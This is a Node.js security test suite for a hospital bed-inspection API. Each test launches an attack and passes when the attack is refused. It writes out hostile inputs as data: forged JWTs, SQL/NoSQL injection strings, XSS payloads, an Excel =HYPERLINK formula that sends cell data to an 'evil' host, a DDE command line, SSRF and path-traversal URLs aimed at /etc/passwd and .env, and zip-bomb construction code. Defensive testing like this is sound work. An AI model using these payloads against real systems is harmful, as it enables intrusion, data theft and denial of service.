// Testes ofensivos (caixa-preta): cada teste é um ataque; passar = o ataque foi barrado.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import jwt from 'jsonwebtoken';
import zlib from 'node:zlib';
import ExcelJS from 'exceljs';
import { buildApp } from '../src/server.js';
import { DEMO_PASSWORD } from '../src/data/seed.js';

let server, base, T = {};
const J = { 'content-type': 'application/json' };
before(async () => {
  server = buildApp().listen(0); await new Promise((r) => server.once('listening', r));
  base = `http://127.0.0.1:${server.address().port}/api`;
  for (const [k, e] of Object.entries({ admin: 'admin@sigrus.demo', gestor: 'gestor@sigrus.demo', fiscal: 'fiscal@sigrus.demo', fiscal2: 'fiscal2@sigrus.demo', consulta: 'consulta@sigrus.demo' }))
    T[k] = (await (await fetch(base + '/auth/login', { method: 'POST', headers: J, body: JSON.stringify({ email: e, password: DEMO_PASSWORD }) })).json()).token;
});
after(() => server.close());
const H = (k, extra = {}) => ({ ...J, ...(T[k] ? { authorization: 'Bearer ' + T[k] } : {}), ...extra });
const call = (k, p, o = {}) => fetch(base + p, { method: o.method || 'GET', headers: H(k, o.headers), body: o.body === undefined ? undefined : typeof o.body === 'string' ? o.body : JSON.stringify(o.body) });
const login = (email, password, headers = {}) => fetch(base + '/auth/login', { method: 'POST', headers: { ...J, ...headers }, body: JSON.stringify({ email, password }) });

/* ---------- Autenticação / tokens ---------- */
test('ATAQUE: JWT forjado (alg=none, segredo errado, sem assinatura, expirado) é rejeitado', async () => {
  const good = jwt.decode(T.fiscal);
  const none = Buffer.from(JSON.stringify({ alg: 'none', typ: 'JWT' })).toString('base64url') + '.' + Buffer.from(JSON.stringify(good)).toString('base64url') + '.';
  const wrong = jwt.sign(good, 'segredo-chutado');
  const expired = jwt.sign({ ...good, exp: Math.floor(Date.now() / 1000) - 10 }, 'x');
  for (const t of [none, wrong, expired, 'abc', '', 'Bearer', good.sub]) {
    const r = await fetch(base + '/dashboard', { headers: { authorization: 'Bearer ' + t } });
    assert.equal(r.status, 401, `token aceito indevidamente: ${String(t).slice(0, 20)}`);
  }
});
test('ATAQUE: token na URL/cookie é ignorado (só cabeçalho Authorization)', async () => {
  assert.equal((await fetch(`${base}/dashboard?token=${T.admin}`)).status, 401);
  assert.equal((await fetch(`${base}/dashboard`, { headers: { cookie: `token=${T.admin}` } })).status, 401);
});
test('ATAQUE: token de uma sessão com sid de outra pessoa não vale (sub/sid amarrados)', async () => {
  const a = jwt.decode(T.admin), f = jwt.decode(T.fiscal);
  // precisa do segredo para forjar; aqui simulamos um vazamento de segredo: mesmo assim sid deve pertencer ao sub
  const { config } = await import('../src/config.js');
  const forged = jwt.sign({ sub: a.sub, sid: f.sid }, config.jwtSecret, { issuer: 'sigrus', expiresIn: '1h' });
  assert.equal((await fetch(base + '/admin/users', { headers: { authorization: 'Bearer ' + forged } })).status, 401);
});
test('sessão: o JWT dura mais que o tempo de inatividade (renovação deslizante real)', () => {
  const p = jwt.decode(T.admin);
  assert.ok(p.exp - p.iat >= 3600 * 8, `JWT expira em ${(p.exp - p.iat) / 60} min: usuário ativo seria deslogado`);
});
test('ATAQUE: força bruta é bloqueada e não dá para fugir trocando X-Forwarded-For', async () => {
  let blocked = 0;
  for (let i = 0; i < 8; i++) {
    const r = await login('gestor@sigrus.demo', 'tentativa' + i, { 'x-forwarded-for': `10.9.${i}.1` });
    if (r.status === 429) blocked++;
  }
  assert.ok(blocked >= 2, 'bloqueio por tentativas não funcionou com XFF falso');
});
test('ATAQUE: senha gigante / corpo gigante antes do login é recusado rápido', async () => {
  const r1 = await login('a@b.com', 'x'.repeat(5000)); assert.ok([400, 401, 413].includes(r1.status));
  const r2 = await fetch(base + '/auth/login', { method: 'POST', headers: J, body: JSON.stringify({ email: 'a@b.com', password: 'x'.repeat(2_000_000) }) });
  assert.equal(r2.status, 413);
});
test('não revela se o e-mail existe (mesma resposta)', async () => {
  const a = await login('naoexiste@x.com', 'Qualquer@123'); const b = await login('fiscal2@sigrus.demo', 'Qualquer@123');
  assert.equal(a.status, b.status); assert.equal((await a.json()).error, (await b.json()).error);
});
test('ATAQUE: injeção SQL/NoSQL/proto no login e filtros não gera erro 500 nem acesso', async () => {
  for (const e of ["' OR 1=1--", '{"$ne":null}', 'admin@sigrus.demo\' --']) assert.equal((await login(e, "' OR '1'='1")).status, 401);
  const r = await fetch(base + '/auth/login', { method: 'POST', headers: J, body: '{"email":{"$ne":"x"},"password":{"$ne":"x"}}' }); assert.equal(r.status, 401);
  for (const q of ["hospitalId[]=a", "sector=' OR 1=1--", '__proto__[x]=1', 'from=;DROP TABLE users', 'bedStatus[$ne]=x'])
    assert.ok((await call('gestor', '/reports/inspections?' + q)).status < 500, q);
  assert.equal((await call('gestor', '/reports/inspections?__proto__[polluted]=1')).status < 500, true);
  assert.equal({}.polluted, undefined);
});
test('JSON malformado = 400 (não 500)', async () => {
  const r = await fetch(base + '/auth/login', { method: 'POST', headers: J, body: '{"email":' }); assert.equal(r.status, 400);
});

/* ---------- Autorização ---------- */
test('ATAQUE: escalonamento de privilégio (gestor/fiscal tentam virar admin)', async () => {
  const users = await (await call('admin', '/admin/users')).json(); const gestor = users.find((u) => u.role === 'gestor');
  for (const k of ['gestor', 'fiscal', 'consulta']) {
    assert.equal((await call(k, `/admin/users/${gestor.id}`, { method: 'PATCH', body: { role: 'administrador' } })).status, 403);
    assert.equal((await call(k, '/admin/users', { method: 'POST', body: { name: 'x', email: 'x@y.com', role: 'administrador', password: 'Forte@Senha123' } })).status, 403);
    assert.equal((await call(k, '/admin/retention/run', { method: 'POST' })).status, 403);
    assert.equal((await call(k, '/integration', { method: 'PUT', body: { baseUrl: 'https://x.com' } })).status, 403);
  }
});
test('ATAQUE: mass assignment — campos extras no corpo não alteram dono/status/perfil', async () => {
  const units = await (await call('fiscal', '/units')).json(); const h = units.find((u) => u.hasBeds);
  const i = await (await call('fiscal', '/inspections', { method: 'POST', body: { unitId: h.id, type: 'Rotina de leitos', fiscalId: 'u_outro', status: 'finalizada', code: 'FIS-HACK' } })).json();
  assert.equal(i.status, 'em_andamento'); assert.notEqual(i.code, 'FIS-HACK'); assert.equal(i.fiscalName, 'Fiscal Demo Um');
  const me = await (await call('fiscal', '/auth/me')).json();
  const r = await call('fiscal', '/auth/password', { method: 'POST', body: { current: DEMO_PASSWORD, next: 'Nova@Senha12345', role: 'administrador', active: true } });
  assert.equal(r.status, 200); const me2 = await (await call('fiscal', '/auth/me')).json(); assert.equal(me2.user.role, me.user.role);
  await call('fiscal', '/auth/password', { method: 'POST', body: { current: 'Nova@Senha12345', next: DEMO_PASSWORD } });
});
test('ATAQUE: IDOR — um fiscal não lê/baixa/altera fiscalização de outro', async () => {
  const list = await (await call('fiscal2', '/inspections')).json(); const mine = new Set(list.map((x) => x.id));
  const all = await (await call('gestor', '/inspections')).json(); const foreign = all.find((x) => !mine.has(x.id));
  assert.ok(foreign);
  assert.equal((await call('fiscal2', `/inspections/${foreign.id}`)).status, 404);
  assert.equal((await call('fiscal2', `/inspections/${foreign.id}/pdf`)).status, 404);
  assert.equal((await call('fiscal2', `/inspections/${foreign.id}/records`, { method: 'POST', body: { bedId: 'x', foundStatus: 'ocupado' } })).status, 404);
  assert.equal((await call('fiscal2', `/inspections/${foreign.id}/finalize`, { method: 'POST', body: {} })).status, 404);
});
test('perfil consulta NÃO enxerga relatórios de fiscalização sem autorização expressa', async () => {
  assert.equal((await call('consulta', '/reports/inspections')).status, 403);
  assert.equal((await call('consulta', '/reports/history')).status, 403);
  assert.equal((await call('consulta', '/inspections')).status, 403);
});
test('rotas administrativas fechadas para quem não é admin', async () => {
  for (const p of ['/admin/users', '/admin/audit', '/admin/access-log', '/admin/security']) for (const k of ['gestor', 'fiscal', 'consulta']) assert.equal((await call(k, p)).status, 403, `${k} ${p}`);
});

/* ---------- Conteúdo malicioso ---------- */
test('ATAQUE: XSS armazenado — HTML/script nas observações é guardado como texto e a API não serve HTML', async () => {
  const units = await (await call('fiscal', '/units')).json(); const h = units.find((u) => u.hasBeds);
  const i = await (await call('fiscal', '/inspections', { method: 'POST', body: { unitId: h.id, type: 'Rotina de leitos' } })).json();
  const beds = await (await call('fiscal', `/units/beds?unitId=${h.id}`)).json();
  const xss = '<img src=x onerror=alert(document.cookie)><script>1</script>';
  const r = await call('fiscal', `/inspections/${i.id}/records`, { method: 'POST', body: { bedId: beds[0].id, foundStatus: 'ocupado', observation: xss } });
  assert.match(r.headers.get('content-type'), /application\/json/);
  assert.equal(r.headers.get('x-content-type-options'), 'nosniff');
  assert.ok(r.headers.get('content-security-policy').includes("script-src 'self'"));
  assert.equal(r.headers.get('cache-control'), 'no-store');
});
test('ATAQUE: injeção de fórmula no Excel exportado (=HYPERLINK, +cmd, @SUM)', async () => {
  const units = await (await call('fiscal', '/units')).json(); const h = units.find((u) => u.hasBeds);
  const i = await (await call('fiscal', '/inspections', { method: 'POST', body: { unitId: h.id, type: 'Extraordinária' } })).json();
  const beds = await (await call('fiscal', `/units/beds?unitId=${h.id}`)).json();
  const evil = ['=HYPERLINK("http://evil/?"&A1,"clique")', '+cmd|\' /C calc\'!A0', '@SUM(1+1)', '-2+3'];
  for (let k = 0; k < evil.length; k++) await call('fiscal', `/inspections/${i.id}/records`, { method: 'POST', body: { bedId: beds[k].id, foundStatus: 'ocupado', observation: evil[k] } });
  await call('fiscal', `/inspections/${i.id}/finalize`, { method: 'POST', body: { notes: '=1+1' } });
  const x = await call('fiscal', '/reports/export?format=xlsx'); assert.equal(x.status, 200);
  const wb = new ExcelJS.Workbook(); await wb.xlsx.load(Buffer.from(await x.arrayBuffer()));
  let found = 0;
  wb.eachSheet((ws) => ws.eachRow((row) => row.eachCell((c) => {
    const v = typeof c.value === 'object' && c.value ? (c.value.formula ?? c.value.text ?? '') : String(c.value ?? '');
    if (typeof c.value === 'object' && c.value?.formula) assert.fail('fórmula real gravada: ' + c.value.formula);
    if (/^[=+\-@\t\r]/.test(v) && evil.some((e) => v.includes(e.slice(1)))) found++;
  })));
  assert.equal(found, 0, 'célula começando com =,+,-,@ foi exportada sem neutralização');
});
test('ATAQUE: foto falsa (não é imagem / SVG / HTML disfarçado) é recusada', async () => {
  const units = await (await call('fiscal', '/units')).json(); const h = units.find((u) => u.hasBeds);
  const i = await (await call('fiscal', '/inspections', { method: 'POST', body: { unitId: h.id, type: 'Rotina de leitos' } })).json();
  const beds = await (await call('fiscal', `/units/beds?unitId=${h.id}`)).json();
  const mk = (mime, bytes) => ({ dataUrl: `data:${mime};base64,${Buffer.from(bytes).toString('base64')}`, authorized: true });
  for (const ph of [mk('image/png', '<html><script>alert(1)</script></html>'), mk('image/jpeg', 'MZ\x90\x00 executável'), mk('image/svg+xml', '<svg onload=alert(1)/>'), { dataUrl: 'javascript:alert(1)', authorized: true }]) {
    const r = await call('fiscal', `/inspections/${i.id}/records`, { method: 'POST', body: { bedId: beds[0].id, foundStatus: 'ocupado', photos: [ph] } });
    assert.equal(r.status, 400);
  }
});

/* ---------- Integração (SSRF, arquivos) ---------- */
test('ATAQUE: SSRF — URL da integração apontando para localhost/metadata/rede interna sensível é recusada', async () => {
  for (const u of ['https://localhost/', 'https://127.0.0.1:4000/', 'https://[::1]/', 'https://2130706433/', 'https://169.254.169.254/latest/meta-data/', 'https://0.0.0.0/', 'https://user:pass@evil.com/', 'file:///etc/passwd', 'http://exemplo.com'])
    assert.equal((await call('admin', '/integration', { method: 'PUT', body: { baseUrl: u } })).status, 400, u);
});
test('ATAQUE: zip bomb em .xlsx é recusado sem estourar memória', async () => {
  const big = Buffer.alloc(300 * 1024 * 1024, 0); // 300 MB de zeros → ~300 KB comprimido
  const def = zlib.deflateRawSync(big, { level: 9 });
  const name = Buffer.from('xl/worksheets/sheet1.xml');
  const lfh = Buffer.alloc(30); lfh.writeUInt32LE(0x04034b50, 0); lfh.writeUInt16LE(20, 4); lfh.writeUInt16LE(8, 8); lfh.writeUInt32LE(0, 14); lfh.writeUInt32LE(def.length, 18); lfh.writeUInt32LE(big.length, 22); lfh.writeUInt16LE(name.length, 26);
  const cd = Buffer.alloc(46); cd.writeUInt32LE(0x02014b50, 0); cd.writeUInt16LE(20, 4); cd.writeUInt16LE(20, 6); cd.writeUInt16LE(8, 10); cd.writeUInt32LE(def.length, 20); cd.writeUInt32LE(big.length, 24); cd.writeUInt16LE(name.length, 28); cd.writeUInt32LE(0, 42);
  const off = lfh.length + name.length + def.length; const eocd = Buffer.alloc(22); eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(1, 8); eocd.writeUInt16LE(1, 10); eocd.writeUInt32LE(cd.length + name.length, 12); eocd.writeUInt32LE(off, 16);
  const zip = Buffer.concat([lfh, name, def, cd, name, eocd]);
  const before = process.memoryUsage().rss;
  const r = await call('admin', '/integration/import', { method: 'POST', body: { filename: 'bomba.xlsx', contentBase64: zip.toString('base64') } });
  assert.equal(r.status, 400);
  assert.ok(process.memoryUsage().rss - before < 200 * 1024 * 1024, 'memória disparou');
});
test('ATAQUE: CSV com fórmulas e colunas pessoais — valores perigosos são neutralizados e dados pessoais descartados', async () => {
  const csv = 'unidade;setor;quarto;leito;situacao;cpf;paciente\nHMA;=cmd|calc;901;01;ocupado;111;Fulano\n';
  const r = await (await call('admin', '/integration/import', { method: 'POST', body: { filename: 'x.csv', contentBase64: Buffer.from(csv).toString('base64'), createUnits: false } })).json();
  assert.deepEqual(r.ignoredPersonal.sort(), ['cpf', 'paciente']);
  const beds = await (await call('admin', '/units/beds')).json();
  assert.ok(!beds.some((b) => /^[=+\-@]/.test(b.sectorName)), 'setor começando com = gravado sem neutralização');
});

/* ---------- Sessão / senha ---------- */
test('trocar a senha derruba as outras sessões do mesmo usuário', async () => {
  const L = async () => (await (await login('gestor@sigrus.demo', DEMO_PASSWORD)).json()).token;
  // o gestor pode estar bloqueado pelos testes de força bruta: usa admin criando usuário novo
  const mk = await call('admin', '/admin/users', { method: 'POST', body: { name: 'Sessao', email: 'sessao@sigrus.demo', role: 'gestor', password: 'Inicial@Forte123' } });
  assert.equal(mk.status, 201);
  const lg = async () => (await (await login('sessao@sigrus.demo', 'Inicial@Forte123')).json());
  const a = (await lg()).token, b = (await lg()).token;
  // 1º acesso: troca obrigatória
  const blocked = await fetch(base + '/dashboard', { headers: { authorization: 'Bearer ' + a } });
  assert.equal(blocked.status, 403); assert.equal((await blocked.json()).mustChangePassword, true);
  const ch = await fetch(base + '/auth/password', { method: 'POST', headers: { ...J, authorization: 'Bearer ' + a }, body: JSON.stringify({ current: 'Inicial@Forte123', next: 'Segunda@Forte456' }) });
  assert.equal(ch.status, 200);
  assert.equal((await fetch(base + '/dashboard', { headers: { authorization: 'Bearer ' + b } })).status, 401, 'sessão antiga continuou válida');
  assert.equal((await fetch(base + '/dashboard', { headers: { authorization: 'Bearer ' + a } })).status, 200);
  void L;
});
test('senhas fracas/óbvias rejeitadas', async () => {
  for (const p of ['12345678', 'Senha123', 'senhasenhasenha', 'ABCDEFGHIJK1!', 'Curta@1'])
    assert.equal((await call('admin', '/admin/users', { method: 'POST', body: { name: 'x', email: `w${Math.random()}@y.com`, role: 'fiscal', password: p } })).status, 400, p);
});

/* ---------- Superfície HTTP ---------- */
test('cabeçalhos de segurança e sem vazamento de informação', async () => {
  const r = await fetch(base + '/health');
  assert.equal(r.headers.get('x-powered-by'), null);
  for (const h of ['x-content-type-options', 'content-security-policy', 'x-frame-options', 'referrer-policy', 'cross-origin-opener-policy']) assert.ok(r.headers.get(h), 'falta ' + h);
  const e = await (await fetch(base + '/rota/inexistente', { headers: H('admin') })).text(); assert.ok(!/at .*\.js|node_modules|stack/i.test(e));
  const health = await (await fetch(base + '/health')).json(); assert.ok(!('db' in health) || !health.db.lastError); // não expõe detalhes de erro internos
});
test('CORS: origem estranha não recebe permissão', async () => {
  const r = await fetch(base + '/dashboard', { headers: { origin: 'https://evil.example', authorization: 'Bearer ' + T.admin } });
  assert.equal(r.headers.get('access-control-allow-origin'), null);
});
test('ATAQUE: path traversal no servidor de arquivos estáticos', async () => {
  const origin = base.replace('/api', '');
  for (const p of ['/../../../etc/passwd', '/%2e%2e/%2e%2e/etc/passwd', '/..%2f..%2fetc/passwd', '/assets/../../../../etc/passwd', '/%00', '/.env', '/../backend/.env']) {
    const r = await fetch(origin + p, { redirect: 'manual' }); const t = await r.text();
    assert.ok(!/root:.*:0:0/.test(t) && !/JWT_SECRET|DATABASE_URL/.test(t), 'vazou conteúdo em ' + p);
  }
});
